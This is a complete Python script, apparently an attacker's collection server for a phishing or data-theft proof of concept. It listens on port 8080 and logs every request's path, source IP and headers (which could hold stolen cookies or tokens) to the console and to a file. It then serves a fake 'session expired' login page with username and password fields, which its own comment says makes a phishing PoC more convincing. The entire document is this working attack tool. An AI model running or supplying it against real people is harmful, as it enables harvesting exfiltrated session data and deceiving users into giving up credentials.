# save as logger.py
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime

class LogHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        print("\n" + "="*60)
        print(f"[{timestamp}] INCOMING REQUEST")
        print(f"Path:    {self.path}")
        print(f"From IP: {self.client_address[0]}")
        print("Headers:")
        for header, value in self.headers.items():
            print(f"  {header}: {value}")
        print("="*60)

        # Log to file as well
        with open("hits.log", "a") as f:
            f.write(f"[{timestamp}] {self.client_address[0]} → {self.path}\n")
            for header, value in self.headers.items():
                f.write(f"  {header}: {value}\n")
            f.write("\n")

        # Send back a fake login page (makes phishing PoC more convincing)
        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()
        self.wfile.write(b"""
            <html><body>
            <h2>Session expired. Please log in again.</h2>
            <form>
              Username: <input type='text'><br>
              Password: <input type='password'><br>
              <input type='submit' value='Login'>
            </form>
            </body></html>
        """)

    def log_message(self, format, *args):
        pass  # suppress default stdout noise

print("Listening on 0.0.0.0:8080...")
HTTPServer(("0.0.0.0", 8080), LogHandler).serve_forever()
